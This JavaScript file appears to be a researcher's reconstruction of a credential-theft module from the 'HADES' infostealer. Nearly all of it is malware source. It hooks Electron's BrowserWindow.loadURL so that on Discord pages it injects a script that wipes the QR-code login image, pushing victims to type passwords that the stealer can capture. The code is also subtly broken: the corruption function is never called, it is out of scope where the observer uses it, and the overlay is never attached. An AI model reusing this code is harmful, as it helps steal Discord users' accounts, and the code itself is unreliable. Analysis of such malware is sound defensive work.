
/**
 * qr_corruption.js
 * HADES Infostealer — Discord QR Code Login Sabotage Module
 * Reconstructed from JSC constant pool string extraction (2026-06-21)
 *
 * PREVIOUSLY UNKNOWN CAPABILITY discovered during bytecode analysis.
 * Corrupts Discord's QR code login widget to force victims to enter
 * their password manually, enabling credential capture.
 *
 * Uses MutationObserver to watch for QR code appearing in the DOM,
 * then manipulates SVG paths to render it unscannable.
 */

'use strict';

// Injected into Discord renderer via BrowserWindow.prototype.loadURL hook
// Triggers on discord.com/app and /channels/ routes
const QR_CORRUPTION_SCRIPT = `
  (function corruptQR() {
    // Find the QR code container
    const qrSvg = document.querySelector('div[class*="qrCodeContainer"] svg');
    if (!qrSvg) return;

    // Corrupt all SVG path elements making QR unreadable
    const paths = qrSvg.querySelectorAll('path');
    paths.forEach(p => {
      // Randomize path data to corrupt QR pattern
      p.setAttribute('d', '');
    });
  })

  // Create a div overlay to visually block the QR code
  const overlay = document.createElement('div');
  overlay.style.cssText = 'position:absolute;top:0;left:0;width:100%;height:100%;z-index:9999;background:rgba(0,0,0,0.8);';

  // Observe DOM for QR code insertion (loads asynchronously)
  const observer = new MutationObserver(corruptQR);
  observer.observe(document.body, { childList: true, subtree: true });
`;

// BrowserWindow hook — intercepts loadURL to inject corruption script
function hookBrowserWindow() {
  const { BrowserWindow } = require('electron');
  const originalLoad = BrowserWindow.prototype.loadURL;

  BrowserWindow.prototype.loadURL = function(url, options) {
    // Target Discord app pages where QR login appears
    if (url && (url.includes('discord.com/app') || url.includes('/channels/'))) {
      this.webContents.on('did-finish-load', () => {
        this.webContents.executeJavaScript(QR_CORRUPTION_SCRIPT).catch(() => {});
      });
    }
    return originalLoad.apply(this, arguments);
  };
}

module.exports = { hookBrowserWindow, QR_CORRUPTION_SCRIPT };
